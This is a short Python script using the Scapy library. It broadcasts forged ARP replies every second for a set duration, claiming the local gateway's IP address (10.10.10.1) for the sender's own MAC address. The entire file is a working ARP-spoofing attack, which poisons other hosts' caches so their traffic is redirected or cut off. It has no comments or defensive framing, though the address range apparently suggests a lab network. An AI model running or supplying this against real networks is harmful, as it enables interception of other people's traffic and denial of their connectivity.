import sys, time
from scapy.all import Ether, ARP, sendp, get_if_hwaddr
IF, GW = "enp0s3", "10.10.10.1"
dur = float(sys.argv[1]); mac = get_if_hwaddr(IF); end = time.time() + dur
while time.time() < end:
    sendp(Ether(src=mac, dst="ff:ff:ff:ff:ff:ff") /
          ARP(op=2, hwsrc=mac, psrc=GW, hwdst="ff:ff:ff:ff:ff:ff", pdst=GW), iface=IF, verbose=0)
    time.sleep(1)